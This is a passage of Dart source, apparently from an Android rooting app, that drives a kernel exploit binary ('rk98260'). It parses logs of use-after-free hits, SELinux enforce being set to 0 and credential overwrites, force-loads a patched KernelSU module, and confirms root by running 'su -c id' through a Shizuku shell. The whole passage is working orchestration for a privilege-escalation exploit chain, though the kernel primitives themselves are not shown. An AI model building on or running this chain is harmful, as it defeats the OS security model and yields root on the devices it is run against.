        'slide=${rep.ksu.slide.isEmpty ? '-' : rep.ksu.slide} finit=${rep.ksu.finitOk} '
        'mods=${rep.ksu.mods} tail=${rep.ksu.tailOk} su=${rep.ksu.suOk}';
    if (sig != _liveSig98260) {
      _liveSig98260 = sig;
      _log('[98260] 进度：$sig');
    }
    notifyListeners();
  }

  /// 解析结果 → 逐阶段状态 / 最终结论
  Future<void> _apply98260Result(C98260Report rep) async {
    // ① uaf
    if (rep.hitCount > 0) {
      final idxs = rep.hits
          .map((a) => 'a${a.index}(order=${a.order ?? '?'})')
          .join(', ');
      _stage(StageId.uaf, StageStatus.ok, detail: '命中 ${rep.hitCount} 次：$idxs');
    } else {
      _stage(StageId.uaf, StageStatus.failed,
          detail: '全部 ${rep.attempts.length} 发未命中（page_freed=0）');
    }
    // ② cap16（含 finit(module.ko)）
    if (rep.cap16Count > 0) {
      final f = rep.finit;
      final fTxt = f.ok == true
          ? 'finit(module.ko) ok=1'
          : (f.ok == false
              ? 'finit(module.ko) 失败 rc=${f.rc} errno=${f.errno}'
              : (f.openFail
                  ? 'finit(module.ko) open 失败 errno=${f.openErrno}'
                  : 'finit(module.ko) 未见日志'));
      _stage(StageId.cap16, StageStatus.ok,
          detail: 'cap16 ${rep.cap16Count} 次 · enforce after reap=0 · $fTxt');
    } else {
      _stage(StageId.cap16, StageStatus.failed, detail: _failDetail98260(rep));
    }
    // ③ KSU 模块（「加载 KernelSU 模块」开着才走；关 ⇒ skipped/未启用）
    final ksuOn = optKsuEnable;
    final suOn = optSuEnable;
    if (!ksuOn) {
      if (rep.ksu.loaded) {
        // 开关关了但 rk98260 还是加载了（例如旧二进制不认 env）→ 照实记 ok
        _stage(StageId.ksu, StageStatus.ok,
            detail: '（「加载 KernelSU 模块」已关，但 rk98260 仍加载了）'
                'slide=${rep.ksu.slide} · kernelsu Live');
      } else {
        _stage(StageId.ksu, StageStatus.skipped,
            detail: '未启用（已关「加载 KernelSU 模块」）');
      }
    } else if (rep.cap16Count > 0) {
      if (rep.ksu.loaded && rep.ksu.finitLoaded && rep.ksu.tailOk) {
        _stage(StageId.ksu, StageStatus.ok,
            detail: 'slide=${rep.ksu.slide} · PATCHED=${rep.ksu.patched} '
                'MISSING=${rep.ksu.missing} · kernelsu Live');
      } else {
        _stage(StageId.ksu, StageStatus.failed, detail: _ksuFailDetail98260(rep));
      }
    }
    // ④ verify（su）—— 「启用 su」关 ⇒ 不启用 sucompat / 不做 su 验证
    final bool ksuLoaded = rep.ksu.loaded;
    if (!ksuOn) {
      if (rep.success) {
        _stage(StageId.verify, StageStatus.ok,
            detail: rep.ksu.suIdLine.isNotEmpty ? rep.ksu.suIdLine : 'su 可用');
      } else {
        _stage(StageId.verify, StageStatus.skipped,
            detail: '未启用（已关「加载 KernelSU 模块」）');
      }
      if (rep.cap16Count > 0) {
        // 只到 uid0 + enforce=0 + cap16 ⇒ 成功状态叫「已越狱（uid0）」（不是 su 可用）
        success = true;
        phase = '已越狱（uid0）';
        lastError = null;
        _log('[98260] ★ 已拿到 uid0 + enforce=0 + cap16'
            '（「加载 KernelSU 模块」已关 ⇒ 未加载 kernelsu / 无 su）');
        await cleanupAfterSuccess();
      } else {
        lastError = _failDetail98260(rep);
        _log('[98260] 结果：${rep.verdictCode}（${rep.attempts.length}/${rep.attemptsMax} 发，'
            '命中 ${rep.hitCount}，cap16 ${rep.cap16Count}）');
        if (!rep.finished) {
          _log('[98260] ⚠ 日志不完整（没看到 SUCCESS/FAIL/TEND）——可能被停止 / 设备重启 / 通道断开');
        }
      }
    } else if (!suOn) {
      if (rep.success) {
        _stage(StageId.verify, StageStatus.ok,
            detail: '（「启用 su」已关，但 su 仍可用）${rep.ksu.suIdLine}');
      } else {
        _stage(StageId.verify, StageStatus.skipped,
            detail: '未启用（已关「启用 su」）');
      }
      if (rep.cap16Count > 0 && ksuLoaded) {
        final kOk = await _verifyKsuKernel(
            ksudPath: k98260Ksud, suPath: rep.success ? 'su' : null);
        if (!kOk) {
          _stage(StageId.verify, StageStatus.failed,
              detail: '内核侧 KSU 版本/协议核对失败');
        } else {
          success = true;
          phase = '已越狱 + KSU 模块已加载（未启用 su）';
          lastError = null;
          _log('[98260] ★ 已越狱 + KSU 模块已加载（未启用 su）：kernelsu Live；'
              '「启用 su」关 ⇒ 不启用 sucompat / 不做 su 验证');
          await cleanupAfterSuccess();
        }
      } else {
        lastError =
            rep.cap16Count > 0 ? _ksuFailDetail98260(rep) : _failDetail98260(rep);
        _log('[98260] 结果：${rep.verdictCode}（${rep.attempts.length}/${rep.attemptsMax} 发，'
            '命中 ${rep.hitCount}，cap16 ${rep.cap16Count}）');
        if (!rep.finished) {
          _log('[98260] ⚠ 日志不完整（没看到 SUCCESS/FAIL/TEND）——可能被停止 / 设备重启 / 通道断开');
        }
      }
    } else if (rep.success) {
      final kOk = await _verifyKsuKernel(ksudPath: k98260Ksud, suPath: 'su');
      if (!kOk) {
        _stage(StageId.verify, StageStatus.failed,
            detail: '内核侧 KSU 版本/协议核对失败');
      } else {
        _stage(StageId.verify, StageStatus.ok,
            detail: rep.ksu.suIdLine.isNotEmpty
                ? rep.ksu.suIdLine
                : 'su -c id = uid=0(root) context=u:r:ksu:s0');
        success = true;
        phase = '越狱成功';
        lastError = null;
        _log('[98260] ★ 全链成功：${rep.ksu.suIdLine}');
        await cleanupAfterSuccess();
      }
    } else {
      if (rep.cap16Count > 0) {
        // rk98260 的 su 自检可能没跑到/时序不对：自己再试一次（此时已无竞态窗口）
        await _run98260Verify();
        if (!success) {
          _stage(StageId.verify, StageStatus.failed,
              detail: 'su 未通过（SU_ID_RC=${rep.ksu.suIdRc ?? '?'} '
                  'SU_CTX_RC=${rep.ksu.suCtxRc ?? '?'}）');
        }
      }
      if (!success) {
        lastError = _failDetail98260(rep);
        _log('[98260] 结果：${rep.verdictCode}（${rep.attempts.length}/${rep.attemptsMax} 发，'
            '命中 ${rep.hitCount}，cap16 ${rep.cap16Count}）');
        if (!rep.finished) {
          _log('[98260] ⚠ 日志不完整（没看到 SUCCESS/FAIL/TEND）——可能被停止 / 设备重启 / 通道断开');
        }
      }
    }
    _advice();
    notifyListeners();
  }

  /// 当前 98260 运行日志里有没有 pending 僵尸（§178）——有则停止/清理时拒绝 pkill rk98260。
  /// 读不到（无 TAG / 日志已不在）⇒ 当作没有（否则就无法停止）。
  Future<bool> _hasPendingZombie98260() async {
    final tag = tag98260;
    if (tag.isEmpty) return false;
    final r = await ShizukuShell.run('cat ${chain98260CabLog(tag)} 2>/dev/null');
    return chain98260HasPendingZombie(r.out);
  }

  /// 98260 的 su 验证（与 64560 的 verify 相同判据，只是候选路径按新版 ksud 排）
  Future<void> _run98260Verify() async {
    _stage(StageId.verify, StageStatus.running, detail: 'su 验证…');
    phase = '验证 su';
    const cands = <String>[
      'su',
      '/system/bin/su',
      '/data/adb/ksu/bin/su',
      '/debug_ramdisk/su',
    ];
    String? hitPath;
    String? hitLine;
    for (final p in cands) {
      final r = await ShizukuShell.run('$p -c id 2>&1');
      final out = r.out.trim();
      final first = out.isEmpty ? '(空)' : out.split('\n').first;
      _log('[98260 verify] $p → $first');
      if (RegExp(r'uid=0\(root\)').hasMatch(out) || out.contains('u:r:ksu:s0')) {
        hitPath = p;
        hitLine = first;
        break;
      }
    }
    if (hitLine != null) {
      _log('[98260 verify] su 可用（$hitPath）：$hitLine ⇒ 核对内核侧 KSU 版本/协议…');
      if (!await _verifyKsuKernel(ksudPath: k98260Ksud, suPath: hitPath)) {
        _stage(StageId.verify, StageStatus.failed,
            detail: '内核侧 KSU 版本/协议核对失败');
        _advice();
        notifyListeners();
        return;
      }
      _stage(StageId.verify, StageStatus.ok, detail: 'su 可用（$hitPath）· $hitLine');
      success = true;
      phase = '越狱成功';
      _log('[98260] ★ su 验证通过：$hitLine');
      await cleanupAfterSuccess();
    } else {
      _stage(StageId.verify, StageStatus.failed, detail: 'su 不可用');
      lastError = 'su 验证失败：kernelsu 模块在，但 su 不可用 —— '
          '打开 KernelSU 管理器一次（让 sucompat 释放 su），或重启后重跑';
    }
    _advice();
    notifyListeners();
  }

  /// 98260 失败原因（一句人话；用于阶段 detail 与 lastError）
  String _failDetail98260(C98260Report rep) {
    if (rep.attempts.isEmpty) return '没有 attempt 记录（rk98260 未启动？）';
    final tr = rep.finished ? '' : '（日志不完整：可能被停止 / 设备重启 / 通道断开）';
    if (rep.hitCount == 0) {
      return '全部 ${rep.attempts.length} 发未命中（page_freed=0）$tr';
    }
    if (rep.foreignCount > 0) {
      final who = rep.attempts
          .where((a) => a.foreignSteal)
          .map((a) => a.foreignDesc)
          .where((s) => s.isNotEmpty)
          .join('; ');
      return '命中 ${rep.hitCount} 次，但目标页被别的进程抢走（$who）$tr';
    }
    if (rep.halfOnly) {
      return '命中 ${rep.hitCount} 次全是 half-fallback 半页（enforce 仍 1 / cap16=0）$tr';
    }
    if (rep.reachedAny) {
      return 'enforce=0 已达成，但 cap16=0（命中到 RZERO/SELINUX 槽，不是 CRED2 槽）$tr';
    }
    return '命中 ${rep.hitCount} 次，但 enforce after reap 仍 1（没到 cap16）$tr';
  }

  /// KSU 段失败原因
  String _ksuFailDetail98260(C98260Report rep) {
    final k = rep.ksu;
    if (!k.hasAny) return 'ksu_load.log 为空（KSU 块未执行）';
    if (k.slide.isEmpty) return 'KSU_SLIDE 缺失（ksu_load.log 没有 slide）';
    if (k.koPatchRc != 0 || k.patched == null) {
      return 'kopatch 失败（KO_PATCH_RC=${k.koPatchRc ?? '?'}，PATCHED=${k.patched ?? '?'} '
          'MISSING=${k.missing ?? '?'}）';
    }
    if (!k.finitLoaded) {
      final e = k.finitErrno;
      return 'finit(KernelSU) 失败（rc=${k.finitRc ?? '?'} errno=${e ?? '?'}'
          '${e == 8 ? ' ENOEXEC：vermagic/slide 不对' : e == 17 ? ' EEXIST：已加载（幂等）' : ''}）';
    }
    if (!k.loaded) {
      return 'KSU_MODS=${k.mods ?? '?'}：finit 返回 ok 但 /proc/modules 里没有 kernelsu';
    }
    if (!k.tailOk) {
      if (k.stepRcs.isNotEmpty) {
        return 'KSU 子命令有失败步（KSU_*_RC=${k.stepRcs.join(',')}；'
            'KSU_MODE=${k.mode.isEmpty ? 'install' : k.mode}）';
      }
      return 'ksud 子命令/ late-load 收尾失败（KSU_LATE_RC=${k.lateRc ?? '?'}）';
    }
    if (!k.suWasEnabled) {
      return '已关闭「启用 su」（SU_ENABLE=0，未做 su 验证）';
    }
    return 'su 未通过（SU_ID_RC=${k.suIdRc ?? '?'}，SU_CTX_RC=${k.suCtxRc ?? '?'}）';
  }

  /// 把关键判据行写进 App 日志（注意：运行期间的 [anchor] 四零证据在完整的 cab 日志里，
  /// 这里只抽高信号行，而且要在运行结束后再调用）
  void _log98260Highlights(C98260Report rep, String cab, String ksu, String finit) {
    final sel = <String>[];
    for (final raw in cab.split('\n')) {
      final l = raw.trimRight();
      if (l.isEmpty) continue;
      final keep = l.startsWith('===== attempt ') ||
          l.startsWith('[slide]') ||
          l.contains('page_freed=1') ||
          l.contains('[rearm] ⑦') ||
          l.contains('[half] ★') ||
          l.contains('[judge] got 来自') ||
          l.contains('enforce after reap') ||
          l.startsWith('[anchor] immediate') ||
          l.contains('SELF FOUR ZERO') ||
          (l.startsWith('attempt ') &&
              (l.contains('达成') || l.contains('未成') || l.contains('干净中止'))) ||
          l.contains('STOP_ON_KSU') ||
          l.contains('pending 僵尸') ||
          l.startsWith('[hold]') ||
          l.startsWith('SUCCESS') ||
          l.startsWith('FAIL') ||
          l.contains('[tpl] 形状汇总') ||
          l.startsWith('[triple] 候选 slab');
      if (keep) sel.add(l);
    }
    for (final raw in ksu.split('\n')) {
      final l = raw.trim();
      if (l.isNotEmpty) sel.add('ksu: $l');
    }
    for (final raw in finit.split('\n')) {
      final l = raw.trim();
      if (l.isNotEmpty) sel.add('finit: $l');
    }
    if (sel.length > 240) sel.removeRange(0, sel.length - 240);
    if (sel.isNotEmpty) { _log('[98260] 关键判据（${sel.length} 行）：'); }
    for (final l in sel) {
      _log('  $l');
    }
  }

  // ---------------------------------------------------------------- 统计持久化

  Future<void> _loadStats() async {
    for (final e in _prefKey.entries) {
      final raw = await ShizukuShell.getPref('${e.value}.stat');
      if (raw != null && raw.contains('/')) {
        final p = raw.split('/');
        final s = _byId[e.key];
        if (s == null) continue;
        s.tries = int.tryParse(p[0]) ?? 0;
        s.hits = int.tryParse(p[1]) ?? 0;
      }
    }
  }

  Future<void> _saveStats() async {
    for (final e in _prefKey.entries) {
      final s = _byId[e.key];
      if (s == null) continue;
      await ShizukuShell.setPref('${e.value}.stat', '${s.tries}/${s.hits}');
    }
  }
}

/// 98260 运行期间的日志增量读取器（直接 dart:io 读设备文件，**不 spawn 任何进程**）。
///
/// 为什么不用 `ShizukuShell.run('cat …')` 轮询：§176 实测表明，运行期间任何 `sh` 进程的
/// `mm_page_alloc` 都可能抢走刚被 free 的目标 slab 页 ⇒ cap16=0。所以只允许纯文件读
/// （已缓存的页读取不占 buddy 页）；读不到（SELinux EACCES）就关掉实时进度，结束后再解析。
class _C98260LiveReader {
  final String cabPath;
  final String ksuPath;
  final String finitPath;
  final StringBuffer _cab = StringBuffer();
  final StringBuffer _ksu = StringBuffer();
  final StringBuffer _finit = StringBuffer();
  final Map<String, int> _off = {};

  _C98260LiveReader({
    required this.cabPath,
    required this.ksuPath,
    required this.finitPath,
  });

  bool _disabled = false;

  void disable() {
    _disabled = true;
  }

  Future<String?> _tail(String path, StringBuffer buf) async {
    final f = File(path);
    if (!await f.exists()) return null;
    final len = await f.length();
    var off = _off[path] ?? 0;
    if (len < off) {
      off = 0;
      buf.clear();
    }
    if (len == off) return null;
    final raf = await f.open(mode: FileMode.read);
    try {
      await raf.setPosition(off);
      final bytes = await raf.read(len - off);
      _off[path] = len;
      buf.write(utf8.decode(bytes, allowMalformed: true));
    } finally {
      await raf.close();
    }
    return buf.toString();
  }

  /// 读一次（有新增才重新解析）；返回 null = 文件没变化
  Future<C98260Report?> poll() async {
    if (_disabled) return null;
    final a = await _tail(cabPath, _cab);
    final b = await _tail(ksuPath, _ksu);
    final c = await _tail(finitPath, _finit);
    if (a == null && b == null && c == null) return null;
    return parse98260Logs(
      cabLog: _cab.toString(),
      ksuLog: _ksu.toString(),
      finitLog: _finit.toString(),
    );
  }
}

/// 一次 shell 读到的 KernelSU 管理器 / 内核现场（见 `RootChain._queryKsuInfoShell`）
class _KsuInfo {
  final String rawOut;
  final bool installed;
  final String rawVersionName;
  final String rawVersionCode;
  final bool ksuDirReady;
  final String suPath;
  final String apkPath;
  final String kernelRelease;
  final String arch;
  final String androidRelease;

  const _KsuInfo({
    required this.rawOut,
    required this.installed,
    required this.rawVersionName,
    required this.rawVersionCode,
    required this.ksuDirReady,
    required this.suPath,
    required this.apkPath,
    required this.kernelRelease,
    required this.arch,
    required this.androidRelease,
  });
}

/// 模板相关操作（从 GitHub 获取 / 本地上传 / 清除 / 内置兜底）的结果（界面直接显示 [message]）
class KsuActionResult {
  final bool ok;

  /// 用户取消（如文件选择器取消）—— 不算错误
  final bool cancelled;
  final String message;

  const KsuActionResult(this.ok, {this.cancelled = false, required this.message});
}
